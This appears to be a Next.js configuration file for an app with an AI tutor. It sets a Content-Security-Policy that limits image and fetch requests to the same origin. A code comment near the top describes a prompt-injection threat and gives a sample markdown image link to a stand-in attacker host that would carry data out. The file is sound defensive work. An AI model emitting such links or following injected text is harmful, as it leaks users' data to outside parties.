import type { NextConfig } from "next";

// Restricts img-src/connect-src to same-origin. The app never renders images
// or makes requests to third-party hosts itself, but the AI tutor's replies
// are rendered as markdown (ReactMarkdown) — if a reply were ever coaxed via
// prompt injection into emitting `![](https://attacker.example/log?...)`,
// this stops the browser from auto-firing that request. script-src/style-src
// stay permissive since next-themes needs an inline script to avoid a
// flash-of-wrong-theme and this isn't a defense against classic script XSS
// (React already escapes rendered content) — it's specifically closing the
// image/fetch-based exfiltration channel.
const CSP = [
  "default-src 'self'",
  // React's development runtime needs eval() for debugging features; without
  // it every page logs a console error and lights up the dev-tools overlay.
  // Production builds never use eval, so the allowance stays dev-only.
  `script-src 'self' 'unsafe-inline'${
    process.env.NODE_ENV === "development" ? " 'unsafe-eval'" : ""
  }`,
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data:",
  "font-src 'self' data:",
  "connect-src 'self'",
  "object-src 'none'",
  "frame-ancestors 'none'",
  "base-uri 'self'",
].join("; ");

const nextConfig: NextConfig = {
  // tesseract.js locates its worker_threads script via a `__dirname`-relative
  // path computed at require time. If Next bundles the package into the
  // server build, that path no longer points at a real file and OCR fails
  // with MODULE_NOT_FOUND. Excluding it from bundling makes it load straight
  // from node_modules at runtime instead, where the relative path is valid.
  serverExternalPackages: ["tesseract.js"],
  async headers() {
    return [
      {
        source: "/(.*)",
        headers: [
          { key: "Content-Security-Policy", value: CSP },
          { key: "X-Content-Type-Options", value: "nosniff" },
          { key: "Referrer-Policy", value: "strict-origin-when-cross-origin" },
        ],
      },
    ];
  },
};

export default nextConfig;
